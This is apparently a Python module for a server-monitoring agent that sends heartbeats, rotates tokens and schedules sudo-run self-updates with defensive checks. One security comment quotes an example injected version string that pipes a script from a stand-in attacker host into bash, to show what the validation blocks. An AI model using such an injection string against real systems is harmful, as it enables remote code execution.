"""
logxal Agent — Heartbeat Reporter

Sends a signed heartbeat ping to /agent/heartbeat every 120 seconds.
Includes public IP detection and agent version.
Also handles token rotation if the backend returns a new token.

Security: The auto-update validates version strings strictly (^\\d+\\.\\d+\\.\\d+$)
and uses shell=False to prevent command injection from a compromised backend.
"""

from __future__ import annotations

import asyncio
import time
from datetime import datetime, timezone
from typing import TYPE_CHECKING, Optional
import hashlib
import platform
import random
import re
import subprocess
import os

import httpx

from collectors.security_runtime import get_runtime_security_coverage
from collectors.system import collect_host_inventory
from utils.config_cache import save_config_cache
from utils.logger import get_logger

if TYPE_CHECKING:
    from config import AgentConfig

logger = get_logger("reporters.heartbeat")

# Cache the public IP (changes rarely; monotonic clock avoids NTP jump issues)
_cached_public_ip: Optional[str] = None
_ip_cache_time: float = 0.0
_ip_cache_failed: bool = False
_IP_CACHE_TTL = 300  # 5 minutes on success
_IP_FAIL_CACHE_TTL = 900  # 15 minutes negative cache on firewalled/air-gapped hosts

_DEFAULT_UPDATE_SCHEDULE_FILE = "/var/log/logxal/logxal-update.scheduled"
_pending_update_tasks: set[asyncio.Task] = set()
_pending_429_retry_task: Optional[asyncio.Task] = None


def _is_update_schedule_active(sched_file: str, *, max_age_seconds: int = 900) -> bool:
    """Return True if update lock exists and is fresher than max_age_seconds; unlink stale locks."""
    if not os.path.exists(sched_file):
        return False
    try:
        st = os.stat(sched_file)
    except OSError:
        return False
    age_seconds = time.time() - st.st_mtime
    if age_seconds > max_age_seconds:
        logger.warning(
            "stale_update_schedule_cleared",
            path=sched_file,
            age_seconds=round(age_seconds, 1),
        )
        try:
            os.remove(sched_file)
        except OSError:
            pass
        return False
    return True


async def _get_public_ip() -> str:
    """Rely on control-plane peer IP resolution without hitting external IP-echo services (`PERF-01`)."""
    return "unknown"


def _safe_inventory() -> dict:
    try:
        return collect_host_inventory()
    except Exception as exc:
        logger.debug("host_inventory_collection_failed", error=str(exc))
        return {}


async def send_hello(
    client: httpx.AsyncClient,
    config: "AgentConfig",
) -> bool:
    """Send authenticated startup handshake to POST /agent/hello.

    Transitions newly registered servers from 'pending' -> 'online', uploads
    initial host hardware inventory, and applies returned config if present.
    """
    try:
        public_ip = await _get_public_ip()
        inventory = await asyncio.to_thread(_safe_inventory)
        payload = {
            "server_id": config.server_id,
            "agent_version": config.agent_version,
            "public_ip": public_ip if public_ip != "unknown" else None,
            "os": f"{platform.system()} {platform.release()}".strip()[:100],
            "arch": platform.machine()[:20],
            **inventory,
        }
        resp = await client.post("/agent/hello", json=payload)
        if resp.status_code == 200:
            data = resp.json()
            backend_config = data.get("config")
            if isinstance(backend_config, dict):
                config.update_from_backend(backend_config)
                await asyncio.to_thread(save_config_cache, backend_config)
            logger.info("agent_hello_acknowledged", server_status=data.get("server_status"))
            return True
        logger.warning("agent_hello_failed", status=resp.status_code, body=resp.text[:200])
        return False
    except Exception as exc:
        logger.warning("agent_hello_error", error=str(exc))
        return False


async def send_heartbeat(
    client: httpx.AsyncClient,
    config: "AgentConfig",
    boot_time: float,
    *,
    _is_retry: bool = False,
) -> None:
    """
    Send a single heartbeat to the backend.

    Args:
        client: shared httpx async client
        config: agent configuration
        boot_time: timestamp of when the agent started (for uptime calc)
    """
    try:
        public_ip = await _get_public_ip()
        if boot_time > 1_000_000_000:
            uptime = max(0, int(time.time() - boot_time))
        else:
            uptime = max(0, int(time.monotonic() - boot_time))

        inventory = await asyncio.to_thread(_safe_inventory)
        payload = {
            "server_id": config.server_id,
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "public_ip": public_ip if public_ip and public_ip != "unknown" else None,
            "agent_version": config.agent_version,
            "uptime_seconds": uptime,
            **inventory,
        }
        sec_cov = get_runtime_security_coverage()
        if sec_cov is not None:
            payload["security_coverage"] = sec_cov

        resp = await client.post("/agent/heartbeat", json=payload)

        if resp.status_code == 200:
            data = resp.json()
            logger.debug("heartbeat_sent", public_ip=public_ip, uptime=uptime)

            backend_config = data.get("config")
            if isinstance(backend_config, dict):
                config.update_from_backend(backend_config)
                await asyncio.to_thread(save_config_cache, backend_config)
                logger.debug("heartbeat_config_applied")

            # Check for token rotation
            new_token = data.get("new_token")
            if new_token and new_token != config.server_token:
                logger.info("token_rotation_detected")
                config.update_token(new_token, client)

            # Check for agent updates
            rollout_pct = data.get("rollout_percentage", 100)
            update_delay = data.get("update_delay_seconds", 10)
            try:
                latest_version = data.get("latest_agent_version")
                if latest_version and latest_version != config.agent_version:
                    # SECURITY: Strict version format validation to prevent command injection.
                    # A compromised backend could send a crafted version string like
                    # "1.0.5; curl evil.com/shell.sh | bash" — the regex blocks this.
                    if not re.match(r'^\d+\.\d+\.\d+$', latest_version):
                        logger.warning(
                            "invalid_version_format_rejected",
                            version=latest_version,
                            reason="version must match ^\\d+\\.\\d+\\.\\d+$",
                        )
                    else:
                        def parse_version(v: str) -> tuple[int, ...]:
                            return tuple(int(x) for x in v.split("."))

                        curr_parts = parse_version(config.agent_version)
                        latest_parts = parse_version(latest_version)

                        if curr_parts < latest_parts:
                            server_hash = int(hashlib.sha256(config.server_id.encode()).hexdigest(), 16) % 100
                            if server_hash < rollout_pct:
                                sched_file = _DEFAULT_UPDATE_SCHEDULE_FILE
                                if not _is_update_schedule_active(sched_file):
                                    delay = max(1, update_delay + random.randint(0, 5))  # noqa: S311  # nosec B311
                                    logger.info("scheduling_agent_update", version=latest_version, delay=delay)
                                    try:
                                        if os.path.islink(sched_file):
                                            raise OSError("Refusing symlink update schedule file")
                                        with open(sched_file, "x", encoding="utf-8") as f:
                                            f.write(latest_version)
                                        try:
                                            os.chmod(sched_file, 0o600)
                                        except OSError:
                                            pass

                                        # SECURITY: Use shell=False with explicit argument list.
                                        # `update.sh` runs under sudoers NOPASSWD and performs its own root
                                        # `systemd-run --wait` cgroup escape (do not invoke unprivileged systemd-run here).
                                        async def run_update_delayed():
                                            opened_log_file = None
                                            try:
                                                await asyncio.sleep(delay)

                                                log_path = "/var/log/logxal/logxal-update.log"
                                                nofollow_flag = getattr(os, "O_NOFOLLOW", 0)

                                                def _nofollow_log_opener(path: str, flags: int) -> int:
                                                    return os.open(path, flags | nofollow_flag, 0o640)

                                                try:
                                                    opened_log_file = open(
                                                        log_path,
                                                        "a",
                                                        encoding="utf-8",
                                                        opener=_nofollow_log_opener,
                                                    )
                                                    log_target = opened_log_file
                                                except OSError as log_exc:
                                                    logger.warning(
                                                        "update_log_open_failed_using_devnull",
                                                        path=log_path,
                                                        error=str(log_exc),
                                                    )
                                                    log_target = subprocess.DEVNULL

                                                # shell=False — no string interpolation, no injection vector
                                                proc = subprocess.Popen(
                                                    ["sudo", "-n", "/opt/logxal/logxal-agent/update.sh", latest_version],
                                                    shell=False,
                                                    start_new_session=True,
                                                    stdin=subprocess.DEVNULL,
                                                    stdout=log_target,
                                                    stderr=log_target,
                                                )
                                                rc = await asyncio.to_thread(proc.wait)
                                                if rc != 0:
                                                    logger.error(
                                                        "agent_update_failed",
                                                        version=latest_version,
                                                        returncode=rc,
                                                    )
                                            except Exception as e:
                                                logger.error("failed_to_execute_update", error=str(e))
                                            finally:
                                                # Hold schedule lock until launcher completes/exits so heartbeats during update
                                                # cannot spawn duplicate concurrent updaters.
                                                try:
                                                    if os.path.exists(sched_file):
                                                        os.remove(sched_file)
                                                except OSError:
                                                    pass
                                                if opened_log_file is not None:
                                                    try:
                                                        opened_log_file.close()
                                                    except Exception:
                                                        pass

                                        task = asyncio.create_task(run_update_delayed())
                                        _pending_update_tasks.add(task)
                                        task.add_done_callback(_pending_update_tasks.discard)
                                    except Exception as e:
                                        logger.error("failed_to_schedule_update", error=str(e))
                                        if os.path.exists(sched_file):
                                            os.remove(sched_file)
            except ValueError:
                logger.warning("invalid_version_format", current=config.agent_version, latest=data.get("latest_agent_version"))

        elif resp.status_code == 429:
            global _pending_429_retry_task
            raw_retry = (resp.headers.get("Retry-After") or "").strip() if hasattr(resp, "headers") else ""
            try:
                retry_after = max(5, min(300, int(float(raw_retry)))) if raw_retry else 15
            except (TypeError, ValueError):
                retry_after = 15
            logger.warning("heartbeat_rate_limited", status=429, retry_after_seconds=retry_after, is_retry=_is_retry)
            if not _is_retry and (_pending_429_retry_task is None or _pending_429_retry_task.done()):
                async def _retry_after_429() -> None:
                    try:
                        await asyncio.sleep(retry_after)
                        await send_heartbeat(client, config, boot_time, _is_retry=True)
                    except asyncio.CancelledError:
                        return

                _pending_429_retry_task = asyncio.create_task(_retry_after_429())
        elif resp.status_code == 401:
            logger.error("heartbeat_auth_failed", status=401)
        else:
            logger.warning(
                "heartbeat_failed",
                status=resp.status_code,
                body=resp.text[:200],
            )

    except httpx.ConnectError:
        logger.warning("heartbeat_failed", reason="connection_refused")
    except httpx.TimeoutException:
        logger.warning("heartbeat_failed", reason="timeout")
    except Exception as e:
        logger.error("heartbeat_error", error=str(e))


async def heartbeat_loop(
    client: httpx.AsyncClient,
    config: "AgentConfig",
    boot_time: float,
    interval: int = 120,
) -> None:
    """
    Continuous heartbeat loop — sends a heartbeat every `interval` seconds.
    Runs forever until cancelled.
    """
    logger.info("heartbeat_loop_started", interval=interval)

    try:
        # Send first heartbeat immediately
        await send_heartbeat(client, config, boot_time)

        while True:
            await asyncio.sleep(interval)
            await send_heartbeat(client, config, boot_time)
    finally:
        for t in list(_pending_update_tasks):
            if not t.done():
                t.cancel()
        if _pending_429_retry_task is not None and not _pending_429_retry_task.done():
            _pending_429_retry_task.cancel()
